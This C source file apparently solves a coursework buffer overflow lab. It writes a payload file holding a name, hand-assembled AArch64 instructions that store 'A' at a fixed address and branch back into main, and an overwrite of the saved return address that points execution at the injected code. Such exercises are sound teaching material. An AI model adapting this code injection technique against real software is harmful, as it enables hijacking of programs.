#include <stdio.h>
#include "miniassembler.h"

int main(void) {
    FILE *psFile;
    size_t i, padding;
    unsigned long ulData, shellcode_addr, pc_addr;
    unsigned int uiData;
    char name[] = "Lakshit";

    psFile = fopen("dataA", "w");

    /* Write name and null terminator, then pad so instructions start on a 4-byte boundary */
    fwrite(name, sizeof(char), sizeof(name), psFile);
    padding = (4 - (sizeof(name) % 4)) % 4;
    for (i = 0; i < padding; i++) {
        putc('\0', psFile);
    }

    shellcode_addr = 0x420058UL + sizeof(name) + padding;
    printf("%lu\n", shellcode_addr);

    /* 1. mov w1, #0x41 ('A') */
    pc_addr = shellcode_addr;
    uiData = MiniAssembler_mov(1, 0x41);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* 2. adr x0, 0x420044 */
    pc_addr = shellcode_addr + 1U * sizeof(unsigned int);
    uiData = MiniAssembler_adr(0, 0x420044UL, pc_addr);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* 3. strb w1, [x0] */
    uiData = MiniAssembler_strb(1, 0);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    uiData = 0xd503201f; 
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* 4. b 0x40089c (<main+64>) */
    pc_addr = shellcode_addr + 4U * sizeof(unsigned int);
    uiData = MiniAssembler_b(0x40089cUL, pc_addr);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* Pad remaining buf[0..47] bytes before overwriting saved x30 */
    for (i = 0; i < (48 - sizeof(name) - padding - 5U * sizeof(unsigned int)); i++) {
        putc('\0', psFile);
    }

    /* Overwrite getName's saved x30 with address of injected instructions */
    ulData = shellcode_addr;
    fwrite(&ulData, sizeof(unsigned long), 1, psFile);

    fclose(psFile);
    return 0;
}